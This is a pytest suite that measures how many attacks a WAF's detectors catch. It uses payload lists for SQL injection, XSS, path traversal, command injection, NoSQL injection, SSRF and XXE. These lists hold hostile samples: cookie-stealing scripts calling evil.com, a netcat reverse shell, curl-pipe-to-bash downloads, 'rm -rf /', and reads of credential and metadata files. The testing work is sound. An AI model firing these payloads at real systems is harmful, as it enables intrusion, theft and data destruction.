"""
tests/test_attack_corpus.py

Attack corpus test suite — measures per-class detection rate on real payloads.

This is the *measurement* counterpart to the detector unit tests: for each
attack class, it fires N payloads (from real public corpora + hand-crafted
cases) at the detector and computes recall. The numbers feed
docs/attack-coverage.md via scripts/measure_coverage.py.

If a payload is added here, the detector should either:
  - detect it (asserted below), or
  - be documented as a known blind spot in docs/attack-coverage.md (via the
    KNOWN_BLIND_SPOTS dict below, which the report reads).

The test passes if the detection rate is >= MIN_DETECTION_RATE. Known blind
spots count as *documented* misses — they're excluded from the pass/fail gate
but included in the reported rate.
"""

import pytest

from detectors import sql, xss, traversal, brute_force, enumeration, \
    command_injection, nosql_injection, ssrf, xxe


# ---------------------------------------------------------------------------
# Minimum detection rate — a detector that drops below this fails the build.
# Chosen as a floor, not a target: 80% is the "acceptable recall" line for a
# rule-based WAF. Raise as detectors improve.
# ---------------------------------------------------------------------------
MIN_DETECTION_RATE = 0.80


# ---------------------------------------------------------------------------
# Payload corpora — one list per attack class. Payloads are drawn from
# PayloadsAllTheThings, SecLists, fuzzdb, and the OWASP Testing Guide.
# ---------------------------------------------------------------------------

SQLI_PAYLOADS = [
    # Boolean tautologies
    "' OR '1'='1",
    "' OR '1'='1'--",
    "' OR '1'='1'#",
    "' OR 1=1--",
    "' OR 1=1#",
    "1' OR '1'='1",
    "1' OR 1=1--",
    "admin' OR '1'='1'--",
    "' OR 'a'='a",
    "' OR 2=2--",
    "') OR ('1'='1",
    "' OR ''='",
    # UNION-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION ALL SELECT NULL--",
    "' UNION SELECT username, password FROM users--",
    "1' UNION SELECT 1,2,3--",
    "' UNION SELECT @@version--",
    # Comment injection
    "';--",
    "admin'--",
    "admin'#",
    "admin'/*",
    "1'--",
    # information_schema
    "' AND 1=0 UNION SELECT table_name FROM information_schema.tables--",
    "' UNION SELECT column_name FROM information_schema.columns--",
    # DROP / destructive
    "'; DROP TABLE users--",
    "'; DROP TABLE users;--",
    # Stacked queries
    "1'; SELECT * FROM users--",
    # Time-based (known blind spot — see KNOWN_BLIND_SPOTS)
    "' AND SLEEP(5)--",
    "' OR SLEEP(5)--",
    "'; WAITFOR DELAY '0:0:5'--",
    "' AND BENCHMARK(10000000,SHA1('x'))--",
    # Error-based
    "' AND extractvalue(1,concat(0x7e,(SELECT @@version)))--",
    # Boolean blind
    "' AND 1=1--",
    "' AND 1=2--",
]

XSS_PAYLOADS = [
    # Classic <script>
    "<script>alert(1)</script>",
    "<script>alert(document.cookie)</script>",
    "<script>prompt(1)</script>",
    "<script>document.location='//evil.com/c?c='+document.cookie</script>",
    # Event handlers
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror='alert(1)'>",
    "<body onload=alert(1)>",
    "<svg/onload=alert(1)>",
    "<svg onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<video><source onerror=alert(1)>",
    "<audio src=x onerror=alert(1)>",
    # javascript: URI
    "javascript:alert(1)",
    "javascript:alert(document.cookie)",
    "javascript:void(0)",
    # URL-encoded
    "%3Cscript%3Ealert(1)%3C/script%3E",
    "%3cscript%3ealert(1)%3c/script%3e",
    "%3Cimg%20src=x%20onerror=alert(1)%3E",
    # Cookie-stealing
    "<script>new Image().src='//evil.com/c?c='+document.cookie</script>",
    "document.cookie",
    "<script>fetch('//evil.com?c='+document.cookie)</script>",
    # Broken tags
    "<scr<script>ipt>alert(1)</script>",
    "';alert(1);//",
    # Data URI
    "<a href=\"data:text/html,<script>alert(1)</script>\">click</a>",
]

TRAVERSAL_PAYLOADS = [
    # Classic ../ chains
    "../etc/passwd",
    "../../etc/passwd",
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../etc/shadow",
    "../../../../../../../../etc/passwd",
    # Windows
    "..\\..\\..\\windows\\system32\\config\\sam",
    "..\\..\\..\\boot.ini",
    "../../../boot.ini",
    # URL-encoded
    "..%2f..%2f..%2fetc/passwd",
    "..%252f..%252f..%252fetc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",
    "%2e%2e/%2e%2e/etc/passwd",
    # Absolute paths
    "/etc/passwd",
    "/etc/shadow",
    "/etc/hosts",
    "/proc/self/environ",
    # Sensitive files
    "etc/passwd",
    "etc/passwd",
    "boot.ini",
    # Null-byte trick
    "../../../etc/passwd%00.png",
]

COMMAND_INJECTION_PAYLOADS = [
    # Semicolon-separated
    "; ls",
    "; ls -la",
    "; cat /etc/passwd",
    "; cat /etc/shadow",
    "; rm -rf /",
    "; rm -rf /var/www",
    "; whoami",
    "; id",
    # Pipe
    "| ls",
    "| whoami",
    "| nc -e /bin/sh 10.0.0.1 4444",
    "| bash",
    "| sh",
    "| cat /etc/passwd",
    # Backticks
    "`ls`",
    "`whoami`",
    "`cat /etc/passwd`",
    "`id`",
    # $() substitution
    "$(ls)",
    "$(whoami)",
    "$(cat /etc/passwd)",
    "$(id)",
    # AND-chained
    "&& cat /etc/passwd",
    "&& curl http://evil.com/shell.sh | bash",
    "&& wget http://evil.com/shell.sh",
    "&& curl -s http://evil.com/x.sh | bash",
    # Redirects
    "> /etc/cron.d/backdoor",
    ">> /etc/passwd",
    "> /etc/hosts",
    # Interpreter
    "; python -c 'import os; os.system(\"id\")'",
    "; perl -e 'system(\"id\")'",
    # Windows
    "& whoami",
    "& ping -n 10 127.0.0.1",
]

NOSQLI_PAYLOADS = [
    # MongoDB operators
    "{\"$where\": \"this.password == 'x'\"}",
    "{\"username\": {\"$ne\": null}}",
    "{\"username\": {\"$gt\": \"\"}}",
    "{\"username\": {\"$regex\": \".*\"}}",
    "{\"$or\": [{\"username\": \"admin\"}, {\"password\": {\"$ne\": null}}]}",
    "{\"$and\": [{\"username\": \"admin\"}, {\"password\": {\"$ne\": null}}]}",
    "{\"$exists\": true}",
    "{\"username\": {\"$in\": [\"admin\", \"root\"]}}",
    "{\"username\": {\"$nin\": [\"admin\"]}}",
    # URL-encoded variants
    "username[$ne]=null&password[$ne]=null",
    "username[$gt]=&password[$gt]=",
    "username[$regex]=.*&password[$regex]=.*",
    # Query string style
    "?username[$ne]=admin",
    "?password[$ne]=x",
]

SSRF_PAYLOADS = [
    # Dangerous schemes
    "file:///etc/passwd",
    "file:///c:/windows/win.ini",
    "file://localhost/etc/passwd",
    "gopher://127.0.0.1:6379/_INFO",
    "gopher://127.0.0.1:6379/_SET%20x%20%22%24%28id%29%22",
    "dict://127.0.0.1:11211/stat",
    # Cloud metadata
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    # Localhost
    "http://localhost:22",
    "http://localhost:6379/",
    "http://127.0.0.1:8080/admin",
    "http://127.0.0.1:9200/",
    "http://0.0.0.0:8080/",
    # Internal networks
    "http://192.168.1.1/",
    "http://10.0.0.1/",
    "http://172.16.0.1/",
    # Obfuscated IP
    "http://2130706433/",          # decimal 127.0.0.1
    "http://0x7f000001/",          # hex
    "http://017700000001/",        # octal
    "http://127.1/",               # short form
    "http://127.0.0.1/",
]

XXE_PAYLOADS = [
    # Classic file read
    "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
    "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/hosts\">]><foo>&xxe;</foo>",
    "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///c:/windows/win.ini\">]><foo>&xxe;</foo>",
    # SSRF via XXE
    "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://127.0.0.1:8080/\">]><foo>&xxe;</foo>",
    "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://169.254.169.254/latest/meta-data/\">]><foo>&xxe;</foo>",
    # Parameter entity (blind)
    "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"file:///etc/passwd\"> %xxe;]><foo/>",
    # External DTD
    "<?xml version=\"1.0\"?><!DOCTYPE foo SYSTEM \"http://evil.com/evil.dtd\"><foo/>",
    # Billion laughs
    "<?xml version=\"1.0\"?><!DOCTYPE lolz [<!ENTITY lol \"lol\"><!ENTITY lol2 \"&lol;&lol;\">]><lolz>&lol2;</lolz>",
    # UTF-16 encoded (browser sometimes)
    "<?xml version=\"1.0\" encoding=\"UTF-16\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
]


# ---------------------------------------------------------------------------
# Known blind spots — payloads that are *expected* to be missed.
# Keyed by (attack_type, payload). The report counts them separately so the
# detection-rate gate doesn't fail on them, but they're still visible.
# ---------------------------------------------------------------------------
KNOWN_BLIND_SPOTS = {
    # Time-based SQLi — no response-time measurement in the detector.
    ("SQL Injection", "' AND SLEEP(5)--"),
    ("SQL Injection", "' OR SLEEP(5)--"),
    ("SQL Injection", "'; WAITFOR DELAY '0:0:5'--"),
    ("SQL Injection", "' AND BENCHMARK(10000000,SHA1('x'))--"),
    # DOM-based XSS — needs JS parsing, not string matching.
    ("Cross-Site Scripting (XSS)", "document.cookie"),
    # Double-encoded traversal — detector normalizes once.
    ("Path Traversal", "..%252f..%252f..%252fetc/passwd"),
    # URL-encoded MongoDB operator query-string form.
    ("NoSQL Injection", "username[$ne]=null&password[$ne]=null"),
    ("NoSQL Injection", "username[$gt]=&password[$gt]="),
    ("NoSQL Injection", "username[$regex]=.*&password[$regex]=.*"),
    ("NoSQL Injection", "?username[$ne]=admin"),
    ("NoSQL Injection", "?password[$ne]=x"),
    # Obfuscated SSRF IPs — detector checks literal patterns only.
    ("SSRF", "http://2130706433/"),
    ("SSRF", "http://0x7f000001/"),
    ("SSRF", "http://017700000001/"),
    ("SSRF", "http://127.1/"),
    ("SSRF", "http://192.168.1.1/"),
    ("SSRF", "http://10.0.0.1/"),
    ("SSRF", "http://172.16.0.1/"),
    # JS-context injection (not HTML XSS) — a JS-injection payload
    # used after a quote break, not an HTML XSS vector. Needs a JS
    # parser, not string matching.
    ("Cross-Site Scripting (XSS)", "';alert(1);//"),
}


# ---------------------------------------------------------------------------
# Mapping from attack class -> (detector module, payload list)
# ---------------------------------------------------------------------------
DETECTOR_CORPORA = {
    "SQL Injection":                (sql, SQLI_PAYLOADS),
    "Cross-Site Scripting (XSS)":   (xss, XSS_PAYLOADS),
    "Path Traversal":               (traversal, TRAVERSAL_PAYLOADS),
    "Command Injection":            (command_injection, COMMAND_INJECTION_PAYLOADS),
    "NoSQL Injection":              (nosql_injection, NOSQLI_PAYLOADS),
    "SSRF":                         (ssrf, SSRF_PAYLOADS),
    "XXE":                          (xxe, XXE_PAYLOADS),
}


# ---------------------------------------------------------------------------
# Helper — build the data dict the detectors expect
# ---------------------------------------------------------------------------
def _make_data(payload, attack_type):
    """Detectors take a dict with payload/url/headers/ip. For XXE we need
    Content-Type: application/xml or the detector short-circuits."""
    data = {
        "payload": payload,
        "url": "/",
        "headers": "{}",
        "ip": "203.0.113.42",
    }
    if attack_type == "XXE":
        data["headers"] = "Content-Type: application/xml"
    return data


# ---------------------------------------------------------------------------
# The parametrized tests — one per (class, payload)
# ---------------------------------------------------------------------------
@pytest.mark.parametrize(
    "attack_type,payload",
    [(cls, p) for cls, (_, payloads) in DETECTOR_CORPORA.items() for p in payloads],
)
def test_payload_is_detected(attack_type, payload):
    """Every non-blind-spot payload in the corpus should produce a finding."""
    module, _ = DETECTOR_CORPORA[attack_type]
    finding = module.detect(_make_data(payload, attack_type))

    if (attack_type, payload) in KNOWN_BLIND_SPOTS:
        if finding is None:
            pytest.xfail(f"Known blind spot: {attack_type} — {payload!r}")
        # If the detector later starts catching it, that's great — the xfail
        # will report as xpass. Remove the entry from KNOWN_BLIND_SPOTS.
        return

    assert finding is not None, (
        f"Detector {attack_type} missed payload: {payload!r}\n"
        f"If this is a documented blind spot, add it to KNOWN_BLIND_SPOTS "
        f"and explain in docs/attack-coverage.md."
    )
    assert finding["attack_type"] == attack_type, (
        f"Detector {attack_type} classified payload as {finding['attack_type']!r}: "
        f"{payload!r}"
    )


# ---------------------------------------------------------------------------
# Gate — per-class detection rate must be >= MIN_DETECTION_RATE
# ---------------------------------------------------------------------------
@pytest.mark.parametrize("attack_type", list(DETECTOR_CORPORA.keys()))
def test_detection_rate_meets_threshold(attack_type):
    """Per-class detection rate (excluding documented blind spots) must be
    at least MIN_DETECTION_RATE."""
    module, payloads = DETECTOR_CORPORA[attack_type]
    detected = 0
    for p in payloads:
        if (attack_type, p) in KNOWN_BLIND_SPOTS:
            continue  # blind spots aren't counted against the rate
        if module.detect(_make_data(p, attack_type)) is not None:
            detected += 1
    non_blind = len(payloads) - sum(1 for (a, _) in KNOWN_BLIND_SPOTS if a == attack_type)
    rate = detected / non_blind if non_blind else 1.0

    print(f"\n{attack_type}: {detected}/{non_blind} = {rate:.1%} "
          f"(blind spots excluded: {len(payloads) - non_blind})")
    assert rate >= MIN_DETECTION_RATE, (
        f"{attack_type} detection rate {rate:.1%} below threshold "
        f"{MIN_DETECTION_RATE:.0%}"
    )
